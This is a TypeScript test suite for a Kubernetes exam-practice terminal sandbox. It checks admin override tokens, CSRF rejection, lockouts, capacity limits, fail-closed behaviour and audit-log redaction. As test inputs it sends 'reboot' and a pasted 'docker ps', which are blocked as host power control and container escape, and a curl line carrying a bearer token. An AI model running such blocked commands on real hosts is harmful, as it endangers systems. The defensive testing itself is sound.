      get: (id: string) => liveSessions.get(id),
      list: () => [...liveSessions.values()],
      attachSocket: () => () => {},
      now: () => new Date(nowMs),
    } as never,
    createPty: async () => {
      const ctrl = makeFakePty({ initialPrompt: 'admin@cka:~$ ' });
      ptyCtrls.push(ctrl);
      return ctrl.pty;
    },
    authNow: () => new Date(nowMs),
    terminalAdminNow: () => new Date(nowMs),
    terminalAdminOverrideTtlMs: 150,
    terminalEnv: {
      CKA_TERMINAL_ADMIN_PASSPHRASE_HASH: adminHash,
      CKA_ADMIN_EMAILS: 'admin@example.com',
    },
  });

  await app.listen({ port: 0, host: '127.0.0.1' });
  const addr = app.server.address();
  assert.ok(addr && typeof addr !== 'string');
  const wsBase = `ws://127.0.0.1:${addr.port}/ws/terminal`;

  try {
    // CSRF Origin check
    const csrfRes = await app.inject({
      method: 'POST',
      url: `/api/sessions/${sessA}/terminal-admin-unlock`,
      headers: { origin: 'https://evil.example', cookie: adminUser.cookie },
      payload: { passphrase: adminPassphrase },
    });
    assert.equal(csrfRes.statusCode, 403);
    assert.equal(csrfRes.headers['cache-control'], 'no-store');
    assert.equal((csrfRes.json() as { error: string }).error, 'CSRF_FORBIDDEN');

    // Cross-account session probing is denied by requireAdmin before ownership
    // disclosure, so the shared admin boundary intentionally returns 403.
    const probeRes = await app.inject({
      method: 'POST',
      url: `/api/sessions/${sessA}/terminal-admin-unlock`,
      headers: { origin, cookie: learnerUser.cookie },
      payload: { passphrase: adminPassphrase },
    });
    assert.equal(probeRes.statusCode, 403);
    assert.equal((probeRes.json() as { error: string }).error, 'FORBIDDEN');

    // Non-admin OAuth user on their own session -> 403 FORBIDDEN & WS available: false
    const nonAdminRes = await app.inject({
      method: 'POST',
      url: `/api/sessions/${sessLearner}/terminal-admin-unlock`,
      headers: { origin, cookie: learnerUser.cookie },
      payload: { passphrase: adminPassphrase },
    });
    assert.equal(nonAdminRes.statusCode, 403);
    assert.equal((nonAdminRes.json() as { error: string }).error, 'FORBIDDEN');

    const learnerWs = new WebSocket(`${wsBase}?session=${sessLearner}`, {
      headers: { origin, cookie: learnerUser.cookie },
    });
    const learnerFrames: ServerTerminalFrame[] = [];
    learnerWs.on('message', (raw) => learnerFrames.push(JSON.parse(raw.toString()) as ServerTerminalFrame));
    await waitFor(() => learnerFrames.some((f) => f.type === 'admin_override'));
    assert.deepEqual(
      learnerFrames.find((f) => f.type === 'admin_override'),
      { type: 'admin_override', active: false, available: false, expiresAt: null },
    );
    learnerWs.close();

    // Admin WS on sessA receives available: true
    const wsA = new WebSocket(`${wsBase}?session=${sessA}`, {
      headers: { origin, cookie: adminUser.cookie },
    });
    const framesA: ServerTerminalFrame[] = [];
    let closeA: { code: number; reason: string } | null = null;
    wsA.on('message', (raw) => framesA.push(JSON.parse(raw.toString()) as ServerTerminalFrame));
    wsA.on('close', (code, reason) => {
      closeA = { code, reason: reason.toString() };
    });
    await waitFor(() => framesA.some((f) => f.type === 'admin_override'));
    assert.deepEqual(
      framesA.find((f) => f.type === 'admin_override'),
      { type: 'admin_override', active: false, available: true, expiresAt: null },
    );

    const wsA2 = new WebSocket(`${wsBase}?session=${sessA}`, {
      headers: { origin, cookie: adminUser.cookie },
    });
    const framesA2: ServerTerminalFrame[] = [];
    wsA2.on('message', (raw) => framesA2.push(JSON.parse(raw.toString()) as ServerTerminalFrame));
    await waitFor(() => framesA2.some((f) => f.type === 'admin_override'));

    const reviewRes = await app.inject({
      method: 'POST',
      url: '/api/admin/terminal-overrides',
      headers: { origin, cookie: adminUser.cookie },
      payload: { sessionId: sessA, command: 'kubectl get pods', blockReason: 'policy', adminReason: 'lifecycle regression' },
    });
    assert.equal(reviewRes.statusCode, 201);
    const reviewId = (reviewRes.json() as { id: string }).id;
    const confirmRes = await app.inject({
      method: 'POST',
      url: `/api/admin/terminal-overrides/${reviewId}/confirm`,
      headers: { origin, cookie: adminUser.cookie },
      payload: { command: 'kubectl get pods' },
    });
    assert.equal(confirmRes.statusCode, 200);
    const confirmed = confirmRes.json() as { token: string };
    const invalidToken = await app.inject({
      method: 'POST',
      url: `/api/sessions/${sessA}/terminal-admin-unlock`,
      headers: { origin, cookie: adminUser.cookie },
      payload: { overrideId: reviewId, token: `${confirmed.token}-invalid`, command: 'kubectl get pods' },
    });
    assert.equal(invalidToken.statusCode, 401);
    assert.equal((invalidToken.json() as { error: string }).error, 'INVALID_OR_REPLAYED_OVERRIDE_TOKEN');
    const unlockRes = await app.inject({
      method: 'POST',
      url: `/api/sessions/${sessA}/terminal-admin-unlock`,
      headers: { origin, cookie: adminUser.cookie },
      payload: { overrideId: reviewId, token: confirmed.token, command: 'kubectl get pods' },
    });
    assert.equal(unlockRes.statusCode, 200);
    assert.equal(unlockRes.headers['cache-control'], 'no-store');
    const unlockedBody = unlockRes.json() as { active: boolean; available: boolean; expiresAt: string };
    assert.equal(unlockedBody.active, true);
    assert.equal(unlockedBody.available, true);
    assert.ok(typeof unlockedBody.expiresAt === 'string');

    const replayRes = await app.inject({
      method: 'POST',
      url: `/api/sessions/${sessA}/terminal-admin-unlock`,
      headers: { origin, cookie: adminUser.cookie },
      payload: { overrideId: reviewId, token: confirmed.token, command: 'kubectl get pods' },
    });
    assert.equal(replayRes.statusCode, 401);
    assert.equal((replayRes.json() as { error: string }).error, 'INVALID_OR_REPLAYED_OVERRIDE_TOKEN');

    // Broadcast { type: "admin_override", active: true } arrives on WS
    await waitFor(() =>
      framesA2.some((f) => f.type === 'admin_override' && f.active === true && f.expiresAt === unlockedBody.expiresAt),
    );

    // While override is active, a Layer-2-blocked command passes through without policy_notice
    wsA2.send(JSON.stringify({ type: 'input', data: 'reboot\n' }));
    await waitFor(() => framesA2.some((f) => f.type === 'output' && f.data.includes('echo:reboot\n')));
    assert.equal(framesA2.filter((f) => f.type === 'policy_notice').length, 0);

    // Manual revoke via body-less POST /api/sessions/:id/terminal-admin-lock
    const lockRes = await app.inject({
      method: 'POST',
      url: `/api/sessions/${sessA}/terminal-admin-lock`,
      headers: { origin, cookie: adminUser.cookie },
    });
    assert.equal(lockRes.statusCode, 200);
    assert.equal(lockRes.headers['cache-control'], 'no-store');
    assert.deepEqual(lockRes.json(), { active: false, available: true, expiresAt: null });

    await waitFor(
      () => framesA2.filter((f) => f.type === 'admin_override' && f.active === false).length >= 2,
    );

    // After manual lock, blocked commands are immediately blocked again!
    wsA2.send(JSON.stringify({ type: 'input', data: 'reboot\n' }));
    await waitFor(() => framesA2.some((f) => f.type === 'policy_notice' && f.code === 'HOST_POWER_CONTROL'));

    // Re-unlock and verify automatic TTL expiry clears override and broadcasts active: false
    const review2 = await app.inject({
      method: 'POST',
      url: '/api/admin/terminal-overrides',
      headers: { origin, cookie: adminUser.cookie },
      payload: { sessionId: sessA, command: 'kubectl get pods', blockReason: 'policy', adminReason: 'expiry regression' },
    });
    assert.equal(review2.statusCode, 201);
    const review2Id = (review2.json() as { id: string }).id;
    const confirm2 = await app.inject({
      method: 'POST',
      url: `/api/admin/terminal-overrides/${review2Id}/confirm`,
      headers: { origin, cookie: adminUser.cookie },
      payload: { command: 'kubectl get pods' },
    });
    assert.equal(confirm2.statusCode, 200);
    const unlock2 = await app.inject({
      method: 'POST',
      url: `/api/sessions/${sessA}/terminal-admin-unlock`,
      headers: { origin, cookie: adminUser.cookie },
      payload: { overrideId: review2Id, token: (confirm2.json() as { token: string }).token, command: 'kubectl get pods' },
    });
    assert.equal(unlock2.statusCode, 200);
    const activeBroadcastsBefore = framesA2.filter((f) => f.type === 'admin_override' && f.active === false).length;
    nowMs += 200; // Advance past 150ms TTL before timer fires
    await waitFor(
      () =>
        framesA2.filter((f) => f.type === 'admin_override' && f.active === false).length >
        activeBroadcastsBefore,
      2_000,
    );

    wsA2.close();
  } finally {
    await app.close();
    store.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

test('Layer 3 (TSB-EDGE-05): TerminalAdminController locks out by BOTH accountId AND clientIp independently across sessions', async () => {
  const pass = generateEphemeralPassphrase();
  const wrong = generateEphemeralPassphrase();
  const hash = await hashPassphrase(pass);
  const cfg = resolveTerminalAdminConfig({
    CKA_TERMINAL_ADMIN_PASSPHRASE_HASH: hash,
    CKA_ADMIN_EMAILS: 'admin1@example.com,admin2@example.com',
  });
  let now = Date.parse('2026-12-18T12:00:00.000Z');
  const ctrl = new TerminalAdminController({ config: cfg, nowMs: () => now });
  try {
    // 3 failures by acct-1 from ip-A across 3 DIFFERENT sessions
    const r1 = await ctrl.attemptUnlock({ sessionId: 's1', accountId: 'acct-1', ipHash: 'ip-A', passphrase: wrong });
    const r2 = await ctrl.attemptUnlock({ sessionId: 's2', accountId: 'acct-1', ipHash: 'ip-A', passphrase: wrong });
    const r3 = await ctrl.attemptUnlock({ sessionId: 's3', accountId: 'acct-1', ipHash: 'ip-A', passphrase: wrong });
    assert.deepEqual(r1, { status: 'invalid', remainingAttempts: 2 });
    assert.deepEqual(r2, { status: 'invalid', remainingAttempts: 1 });
    assert.deepEqual(r3, { status: 'locked_out', retryAfterSeconds: 900, triggeredLockout: true });

    // Same account from a DIFFERENT IP is still locked out!
    const diffIp = await ctrl.attemptUnlock({ sessionId: 's4', accountId: 'acct-1', ipHash: 'ip-B', passphrase: pass });
    assert.equal(diffIp.status, 'locked_out');

    // DIFFERENT account from the SAME IP is also locked out!
    const diffAcct = await ctrl.attemptUnlock({ sessionId: 's5', accountId: 'acct-2', ipHash: 'ip-A', passphrase: pass });
    assert.equal(diffAcct.status, 'locked_out');
  } finally {
    ctrl.close();
  }
});

test('attachTerminal wraps every PTY chunk in output frame and blocks pasted multi-line restricted commands before PTY write', () => {
  let onDataCb: ((data: string) => void) | null = null;
  let onMsgCb: ((data: string) => void) | null = null;
  const ptyWrites: string[] = [];
  const wsSent: string[] = [];
  const decisions: string[] = [];

  const pty: PtyProcessLike = {
    onData: (h) => {
      onDataCb = h;
    },
    onExit: () => {},
    write: (d) => ptyWrites.push(d),
    resize: () => {},
    kill: () => {},
  };
  const socket: TerminalSocket = {
    send: (d) => wsSent.push(d),
    close: () => {},
    onMessage: (h) => {
      onMsgCb = h;
    },
    onClose: () => {},
  };

  attachTerminal(socket, pty, {
    onPolicyDecision: (_line, decision) => decisions.push(decision.code),
  });

  onDataCb!('welcome\r\n');
  assert.deepEqual(wsSent, [JSON.stringify({ type: 'output', data: 'welcome\r\n' })]);

  // Multi-line paste containing a blocked command is stopped before execution
  onMsgCb!(JSON.stringify({ type: 'input', data: 'echo ok\ndocker ps\necho after\n' }));
  assert.deepEqual(decisions, ['CONTAINER_OR_HOST_ESCAPE']);
  assert.equal(ptyWrites.includes('echo ok\n'), true);
  assert.equal(ptyWrites.some((w) => w.includes('docker ps')), false);
  assert.equal(ptyWrites.some((w) => w.includes('echo after')), false);
  assert.equal(ptyWrites.includes('\x03'), true);
});

test('WS fail-closed: /ws/terminal returns 1013 SANDBOX_CAPACITY_EXCEEDED when cap reached and 1011 SANDBOX_UNAVAILABLE in public mode when Docker fails', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'cka-ws-failclosed-'));
  const hostKc = join(dir, 'kc.yaml');
  writeFileSync(hostKc, SAMPLE_HOST_KUBECONFIG, 'utf8');

  const okDockerRunner: CommandRunner = {
    async run(_cmd, args): Promise<CommandResult> {
      if (args[0] === 'inspect' && args[2] === '{{.Config.Image}}') {
        return { code: 0, stdout: 'kindest/node:v1.35.1\n', stderr: '' };
      }
      if (args[0] === 'network' && args[1] === 'inspect') {
        return { code: 1, stdout: '', stderr: '' };
      }
      return { code: 0, stdout: '', stderr: '' };
    },
  };

  const sess1 = {
    id: 'sess-ws-cap-1',
    status: 'running' as const,
    cluster: { name: 'cka-wscap1', context: 'kind-cka-wscap1', kubeconfig: hostKc },
    createdAt: '2026-12-18T10:00:00.000Z',
  };
  const sess2 = {
    id: 'sess-ws-cap-2',
    status: 'running' as const,
    cluster: { name: 'cka-wscap2', context: 'kind-cka-wscap2', kubeconfig: hostKc },
    createdAt: '2026-12-18T10:00:00.000Z',
  };

  const capApp = buildServer({
    content: loadContent(),
    sessions: {
      get: (id: string) => (id === sess1.id ? sess1 : id === sess2.id ? sess2 : undefined),
      list: () => [sess1, sess2],
      attachSocket: () => () => {},
      now: () => new Date('2026-12-18T10:00:00.000Z'),
    } as never,
    createPty: async () => makeFakePty({ initialPrompt: '$ ' }).pty,
    terminalSandboxRunner: okDockerRunner,
    terminalEnv: { CKA_TERMINAL_SANDBOX_MODE: 'container', CKA_TERMINAL_MAX_SANDBOXES: '1' },
  });

  await capApp.listen({ port: 0, host: '127.0.0.1' });
  const capAddr = capApp.server.address();
  assert.ok(capAddr && typeof capAddr !== 'string');

  try {
    // Session 1 occupies the single sandbox slot
    const ws1 = new WebSocket(`ws://127.0.0.1:${capAddr.port}/ws/terminal?session=${sess1.id}`);
    const f1: ServerTerminalFrame[] = [];
    ws1.on('message', (raw) => f1.push(JSON.parse(raw.toString()) as ServerTerminalFrame));
    await waitFor(() => f1.some((f) => f.type === 'admin_override'));

    // Session 2 exceeds CKA_TERMINAL_MAX_SANDBOXES=1 -> closes with 1013 SANDBOX_CAPACITY_EXCEEDED
    const ws2 = new WebSocket(`ws://127.0.0.1:${capAddr.port}/ws/terminal?session=${sess2.id}`);
    const close2 = await new Promise<{ code: number; reason: string }>((resolveClose) => {
      ws2.once('close', (code, reason) => resolveClose({ code, reason: reason.toString() }));
    });
    assert.deepEqual(close2, { code: 1013, reason: 'SANDBOX_CAPACITY_EXCEEDED' });
    ws1.close();
  } finally {
    await capApp.close();
  }

  // Public mode with broken Docker fails closed with 1011 SANDBOX_UNAVAILABLE and 0 PTY spawns
  const store = openStore(join(dir, 'pub.db'));
  const user = seedAccountSession(store, {
    providerSub: 'sub-pub-fail',
    email: 'owner@example.com',
    name: 'Owner',
    rawToken: `tok-pub-${randomBytes(8).toString('hex')}`,
  });
  store.createSession({
    id: sess1.id,
    accountId: user.accountId,
    kind: 'exercise',
    examId: null,
    exerciseNumber: 1,
    status: 'running',
    clusterName: sess1.cluster.name,
    createdAt: '2026-12-18T10:00:00.000Z',
  });
  let ptySpawns = 0;
  const failApp = buildServer({
    content: loadContent(),
    store,
    sessions: {
      get: (id: string) => (id === sess1.id ? sess1 : undefined),
      list: () => [sess1],
      attachSocket: () => () => {},
      now: () => new Date('2026-12-18T10:00:00.000Z'),
    } as never,
    createPty: async () => {
      ptySpawns += 1;
      return makeFakePty({ initialPrompt: '$ ' }).pty;
    },
    terminalSandboxRunner: {
      async run() {
        return { code: 1, stdout: '', stderr: 'Docker daemon unavailable' };
      },
    },
    authEnv: {
      CKA_PUBLIC_MODE: 'true',
      CKA_AUTH_ALLOWED_EMAILS: 'owner@example.com',
      CKA_ALLOWED_ORIGINS: 'https://cka.example.com',
    },
    terminalEnv: {
      CKA_PUBLIC_MODE: 'true',
      CKA_SANDBOX_RUNTIME_DIR: getSharedTestSandboxRuntimeDir(),
    },
  });
  await failApp.listen({ port: 0, host: '127.0.0.1' });
  const failAddr = failApp.server.address();
  assert.ok(failAddr && typeof failAddr !== 'string');

  try {
    const wsFail = new WebSocket(`ws://127.0.0.1:${failAddr.port}/ws/terminal?session=${sess1.id}`, {
      headers: { origin: 'https://cka.example.com', cookie: user.cookie },
    });
    const framesFail: ServerTerminalFrame[] = [];
    const closeFail = await new Promise<{ code: number; reason: string }>((resolveClose) => {
      wsFail.on('message', (raw) => framesFail.push(JSON.parse(raw.toString()) as ServerTerminalFrame));
      wsFail.once('close', (code, reason) => resolveClose({ code, reason: reason.toString() }));
    });
    assert.deepEqual(closeFail, { code: 1011, reason: 'SANDBOX_UNAVAILABLE' });
    assert.equal(ptySpawns, 0, 'Fail-closed public mode must never spawn unsandboxed host PTY');
    assert.ok(framesFail.every((f) => f.type === 'output'));
  } finally {
    await failApp.close();
    store.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

// ---------------------------------------------------------------------------
// 7. SRE P0-2..3, P1-1..3, P2-1 & Security SEC-40-01..03 Regression Tests
// ---------------------------------------------------------------------------

test('SRE P0-2: createCliServer enables startup and shutdown orphan sandbox sweep when options.runner is omitted', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'cka-cli-sweep-'));
  const dockerOps: string[][] = [];
  const fakeSandboxRunner: CommandRunner = {
    async run(cmd, args): Promise<CommandResult> {
      if (cmd === 'docker') {
        dockerOps.push([...args]);
        if (args[0] === 'ps') return { code: 0, stdout: 'orphan-cli-ctr\n', stderr: '' };
        if (args[0] === 'network' && args[1] === 'ls') return { code: 0, stdout: '', stderr: '' };
      }
      return { code: 0, stdout: '', stderr: '' };
    },
  };

  try {
    const srv = await createCliServer({
      dbPath: join(dir, 'cli.db'),
      workDir: join(dir, 'kubeconfigs'),
      skipKubectlDetection: true,
      webDistDir: null,
      env: {},
      terminalSandboxRunner: fakeSandboxRunner,
    });

    // Startup sweep fires asynchronously when options.runner is omitted
    await waitFor(() => dockerOps.some((a) => a[0] === 'rm' && a[1] === '-f' && a[2] === 'orphan-cli-ctr'));
    const startupPsCount = dockerOps.filter((a) => a[0] === 'ps').length;
    assert.ok(startupPsCount >= 1);

    // Shutdown sweep also runs on app.close()
    await srv.app.close();
    const afterClosePsCount = dockerOps.filter((a) => a[0] === 'ps').length;
    assert.ok(afterClosePsCount > startupPsCount, 'createCliServer must also run shutdown orphan sweep on app.close()');
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('startup preserves only fresh interrupted sessions with a recoverable cluster', () => {
  const now = Date.parse('2026-12-30T10:00:00.000Z');
  const kept = recoverableSandboxSessionIds([
    { id: 'running', status: 'running', clusterName: 'cka-running', updatedAt: '2020-01-01T00:00:00.000Z' },
    { id: 'interrupted-fresh', status: 'interrupted', clusterName: 'cka-fresh', updatedAt: '2026-12-30T09:55:00.000Z' },
    { id: 'interrupted-old', status: 'interrupted', clusterName: 'cka-old', updatedAt: '2026-12-29T10:00:00.000Z' },
    { id: 'interrupted-no-cluster', status: 'interrupted', clusterName: null, updatedAt: '2026-12-30T09:55:00.000Z' },
  ], now);
  assert.deepEqual([...kept].sort(), ['interrupted-fresh', 'running']);
});

test('SRE P0-3: reconnect generation token prevents stale cleanup from reaping new container, and synchronous slot reservation prevents async maxSandboxes TOCTOU', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'cka-p0-3-'));
  const hostKc = join(dir, 'kc.yaml');
  writeFileSync(hostKc, SAMPLE_HOST_KUBECONFIG, 'utf8');

  const dockerCalls: string[][] = [];
  const createdNets = new Set<string>();
  const delayedDockerRunner: CommandRunner = {
    async run(_cmd, args): Promise<CommandResult> {
      // Simulate real Docker CLI latency to expose any async TOCTOU race
      await new Promise((r) => setTimeout(r, 15));
      dockerCalls.push([...args]);
      if (args[0] === 'inspect' && args[2] === '{{.Config.Image}}') {
        return { code: 0, stdout: 'kindest/node:v1.35.1\n', stderr: '' };
      }
      if (args[0] === 'inspect' && args[2]?.includes('IPAddress')) {
        return { code: 0, stdout: '172.26.0.2\n', stderr: '' };
      }
      if (args[0] === 'network' && args[1] === 'inspect') {
        const net = args[args.length - 1]!;
        return createdNets.has(net) ? { code: 0, stdout: 'id\n', stderr: '' } : { code: 1, stdout: '', stderr: '' };
      }
      if (args[0] === 'network' && args[1] === 'create') {
        createdNets.add(args[args.length - 1]!);
        return { code: 0, stdout: 'id\n', stderr: '' };
      }
      return { code: 0, stdout: '', stderr: '' };
    },
  };

  const runtimeFixture = createTestSandboxRuntimeDir('p0-3-');
  const mgr = new TerminalSandboxManager({
    runner: delayedDockerRunner,
    env: { CKA_PUBLIC_MODE: 'true', CKA_SANDBOX_RUNTIME_DIR: runtimeFixture.dir },
    publicMode: true,
  });

  try {
    // 1. Reconnect self-destruct race: launch gen 1, reconnect gen 2, then stale gen 1 cleanup fires -> MUST no-op!
    const l1 = await mgr.prepareLaunch({
      sessionId: 'sess-race-1',
      clusterName: 'cka-race1',
      kubeconfig: hostKc,
      isAdminOverrideActive: () => false,
      onPolicyEvent: () => {},
    });
    assert.equal(l1.launchGeneration, 1);

    const l2 = await mgr.prepareLaunch({
      sessionId: 'sess-race-1',
      clusterName: 'cka-race1',
      kubeconfig: hostKc,
      isAdminOverrideActive: () => false,
      onPolicyEvent: () => {},
    });
    assert.equal(l2.launchGeneration, 2);

    const rmCallsBeforeStaleCleanup = dockerCalls.filter((a) => a[0] === 'rm' && a[1] === '-f').length;
    // Delayed stale cleanup from generation 1 fires AFTER generation 2 is live
    await l1.cleanupContainerOnly();

    assert.equal(
      dockerCalls.filter((a) => a[0] === 'rm' && a[1] === '-f').length,
      rmCallsBeforeStaleCleanup,
      'Stale generation cleanup must NEVER docker rm -f the newly launched container',
    );
    assert.equal(mgr.hasActiveContainer('sess-race-1'), true);
    assert.equal(existsSync(l2.artifactDir), true, 'Stale cleanup must not delete new artifactDir');
    assert.equal(existsSync(l2.broker.socketPath), true, 'Stale cleanup must not close new broker socket');

    await mgr.teardownSessionSandbox('sess-race-1');
    assert.equal(mgr.activeContainerCount(), 0);

    // 2. Async maxSandboxes TOCTOU: concurrent Promise.all burst of 5 distinct sessions against maxSandboxes=3
    const burst = await Promise.allSettled(
      ['burst-1', 'burst-2', 'burst-3', 'burst-4', 'burst-5'].map((sid, idx) =>
        mgr.prepareLaunch({
          sessionId: sid,
          clusterName: `cka-burst${idx + 1}`,
          kubeconfig: hostKc,
          isAdminOverrideActive: () => false,
          onPolicyEvent: () => {},
        }),
      ),
    );
    const succeeded = burst.filter((r) => r.status === 'fulfilled');
    const failed = burst.filter((r) => r.status === 'rejected') as PromiseRejectedResult[];
    assert.equal(succeeded.length, 3, 'Strictly 3 concurrent sessions may succeed against maxSandboxes=3');
    assert.equal(failed.length, 2, 'Excess concurrent sessions must fail closed immediately');
    for (const f of failed) {
      assert.ok(f.reason instanceof SandboxCapacityError);
    }
    assert.equal(mgr.activeContainerCount(), 3);
  } finally {
    await mgr.close();
    rmSync(dir, { recursive: true, force: true });
    runtimeFixture.cleanup();
  }
});

test('SRE P1-1: cka_ssh parses broker JSON via jq (no python3/node on PATH) preserving trailing newlines, stderr, and non-zero exitCode', async (t) => {
  // Check jq & curl exist on test host (standard on Ubuntu CI & macOS)
  let jqPath = '';
  let curlPath = '';
  try {
    jqPath = execFileSync('/bin/sh', ['-c', 'command -v jq'], { encoding: 'utf8' }).trim();
    curlPath = execFileSync('/bin/sh', ['-c', 'command -v curl'], { encoding: 'utf8' }).trim();
  } catch {
    t.skip('jq or curl not installed on host');
    return;
  }

  const dir = mkdtempSync(join(tmpdir(), 'cka-jq-ssh-'));
  const socketPath = join(dir, 'broker.sock');
  const token = randomBytes(32).toString('hex');
  const jqOnlyBinDir = join(dir, 'jq-only-bin');
  mkdirSync(jqOnlyBinDir, { recursive: true });
  symlinkSync(jqPath, join(jqOnlyBinDir, 'jq'));
  symlinkSync(curlPath, join(jqOnlyBinDir, 'curl'));
  for (const tool of ['mktemp', 'rm']) {
    const p = execFileSync('/bin/sh', ['-c', `command -v ${tool}`], { encoding: 'utf8' }).trim();
    symlinkSync(p, join(jqOnlyBinDir, tool));
  }

  const fakeRunner: CommandRunner = {
    async run(): Promise<CommandResult> {
      return {
        code: 42,
        stdout: 'line-one\nline-two\n\n',
        stderr: 'warn-on-stderr\n',
      };
    },
  };

  const broker = new TerminalSessionBroker({
    sessionId: 'sess-jq-1',
    clusterName: 'cka-jq1',
    socketPath,
    token,
    runner: fakeRunner,
    isAdminOverrideActive: () => false,
    onPolicyEvent: () => {},
  });

  try {
    await broker.start();
    const bootstrap = examShellBootstrap({
      clusterName: 'cka-jq1',
      kubeconfig: '/tmp/k',
      sandboxBroker: { socketPath, token, context: 'workstation' },
    });
    const rcPath = join(dir, 'rc.sh');
    writeFileSync(rcPath, `${bootstrap}\n`, 'utf8');

    // Run `cka_ssh control-plane "crictl ps"` with ONLY jq/curl/mktemp/rm on PATH (NO python3, NO node!)
    // Use async execFile so the Node.js event loop stays free to serve TerminalSessionBroker!
    const stdoutFile = join(dir, 'out.txt');
    const stderrFile = join(dir, 'err.txt');
    const exitCode = await new Promise<number>((resolveExit) => {
      execFile(
        '/bin/bash',
        [
          '-c',
          `source "${rcPath}"; cka_ssh control-plane "crictl ps" >"${stdoutFile}" 2>"${stderrFile}"`,
        ],
        {
          env: {
            PATH: jqOnlyBinDir,
            HOME: dir,
          },
        },
        (err) => {
          if (!err) {
            resolveExit(0);
            return;
          }
          const code = (err as { code?: number | string }).code;
          resolveExit(typeof code === 'number' ? code : -1);
        },
      );
    });

    assert.equal(exitCode, 42, 'Non-zero exitCode from broker must propagate accurately via jq');
    assert.equal(
      readFileSync(stdoutFile, 'utf8'),
      'line-one\nline-two\n\n',
      'jq -j must preserve exact stdout including trailing newlines',
    );
    assert.equal(readFileSync(stderrFile, 'utf8'), 'warn-on-stderr\n');
  } finally {
    await broker.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

test('SRE P1-2: policyCode survives redactForLoki unredacted and Production (lokiShipper=null) emits redacted structured audit logs', async () => {
  const secretToken = `tok_${randomBytes(12).toString('hex')}`;
  const redactedObj = redactForLoki(
    {
      event: 'terminal_policy_event',
      policyCode: 'HOST_POWER_CONTROL',
      commandPreview: `curl -H "Authorization: Bearer ${secretToken}" http://example.com`,
    },
    [secretToken],
  ) as Record<string, unknown>;
  assert.equal(redactedObj.policyCode, 'HOST_POWER_CONTROL', 'policyCode must NOT be redacted as OAuth code');
  assert.equal(String(redactedObj.commandPreview).includes(secretToken), false);
  assert.match(String(redactedObj.commandPreview), /\[REDACTED\]/);
  const auditDir = mkdtempSync(join(tmpdir(), 'cka-p1-2-audit-'));
  const auditStore = openStore(join(auditDir, 'audit.db'));
  auditStore.appendAdminAudit!({ actorAccountId: 'admin-1', action: 'terminal_override_denied', targetType: 'terminal_override', targetId: 'override-1', metadata: { outcome: 'denied', policyCode: redactedObj.policyCode }, createdAt: new Date().toISOString() });
  assert.equal(auditStore.listAdminAudit!(1)[0]?.action, 'terminal_override_denied');
  auditStore.close();
  rmSync(auditDir, { recursive: true, force: true });

  // Server with lokiShipper: null (EC2 Production mode) emits redacted JSON lines to journald/stdout fallback
  const dir = mkdtempSync(join(tmpdir(), 'cka-p1-2-'));
  const store = openStore(join(dir, 'prod.db'));
  const adminPass = generateEphemeralPassphrase();
  const adminHash = await hashPassphrase(adminPass);
  const adminUser = seedAccountSession(store, {
    providerSub: 'sub-p12-admin',
    email: 'admin@example.com',
    name: 'Admin',
    rawToken: `tok-p12-${randomBytes(8).toString('hex')}`,
  });
  store.updateAuthAccountModeration(adminUser.accountId, 'admin', false);
  const sessId = 'sess-p12-prod';
  store.createSession({
    id: sessId,
    accountId: adminUser.accountId,
    kind: 'exercise',
    examId: null,
    exerciseNumber: 1,
    status: 'running',
    clusterName: 'cka-p12',
    createdAt: '2026-12-18T10:00:00.000Z',
  });
  const liveSession = {
    id: sessId,
    status: 'running' as const,
    cluster: { name: 'cka-p12', context: 'kind-cka-p12', kubeconfig: '/tmp/fake-p12' },
    createdAt: '2026-12-18T10:00:00.000Z',
  };

  const stdoutLines: string[] = [];
  const app = buildServer({
    content: loadContent(),
    store,
    sessions: {
      get: (id: string) => (id === sessId ? liveSession : undefined),
      list: () => [liveSession],
      attachSocket: () => () => {},
      now: () => new Date('2026-12-18T10:00:00.000Z'),
    } as never,
    createPty: async () => makeFakePty({ initialPrompt: '$ ' }).pty,
    lokiShipper: null,
    terminalAuditStdout: (line) => stdoutLines.push(line),
    terminalEnv: {
      CKA_TERMINAL_ADMIN_PASSPHRASE_HASH: adminHash,
      CKA_ADMIN_EMAILS: 'admin@example.com',
    },
  });

  await app.listen({ port: 0, host: '127.0.0.1' });
  const addr = app.server.address();
  assert.ok(addr && typeof addr !== 'string');

  try {
    const ws = new WebSocket(`ws://127.0.0.1:${addr.port}/ws/terminal?session=${sessId}`, {
      headers: { origin: 'http://localhost:5173', cookie: adminUser.cookie },
    });
    const frames: ServerTerminalFrame[] = [];
    ws.on('message', (raw) => frames.push(JSON.parse(raw.toString()) as ServerTerminalFrame));
    await waitFor(() => frames.some((f) => f.type === 'admin_override'));

    ws.send(JSON.stringify({ type: 'input', data: `reboot # Bearer ${secretToken}\n` }));
    await waitFor(() => stdoutLines.some((l) => l.includes('terminal_policy_event')));

    const policyLog = JSON.parse(stdoutLines.find((l) => l.includes('terminal_policy_event'))!) as Record<string, unknown>;
    assert.equal(policyLog.policyCode, 'HOST_POWER_CONTROL');
    assert.equal(JSON.stringify(policyLog).includes(secretToken), false);

    // A legacy passphrase is no longer accepted at the terminal boundary. Use
    // the current scoped review token and verify invalid redemption is denied
    // without leaking the attempted token or configured hash.
    const reviewRes = await app.inject({
      method: 'POST',
      url: '/api/admin/terminal-overrides',
      headers: { origin: 'http://localhost:5173', cookie: adminUser.cookie },
      payload: { sessionId: sessId, command: 'kubectl get pods', blockReason: 'policy', adminReason: 'audit regression' },
    });
    assert.equal(reviewRes.statusCode, 201);
    const reviewId = (reviewRes.json() as { id: string }).id;
    const confirmRes = await app.inject({
      method: 'POST',
      url: `/api/admin/terminal-overrides/${reviewId}/confirm`,
      headers: { origin: 'http://localhost:5173', cookie: adminUser.cookie },
      payload: { command: 'kubectl get pods' },
    });
    assert.equal(confirmRes.statusCode, 200);
    const confirmed = confirmRes.json() as { token: string };
    const failRes = await app.inject({
      method: 'POST',
      url: `/api/sessions/${sessId}/terminal-admin-unlock`,
      headers: { origin: 'http://localhost:5173', cookie: adminUser.cookie },
      payload: { overrideId: reviewId, token: `${confirmed.token}-invalid`, command: 'kubectl get pods' },
    });
    assert.equal(failRes.statusCode, 401);
    assert.equal((failRes.json() as { error: string }).error, 'INVALID_OR_REPLAYED_OVERRIDE_TOKEN');
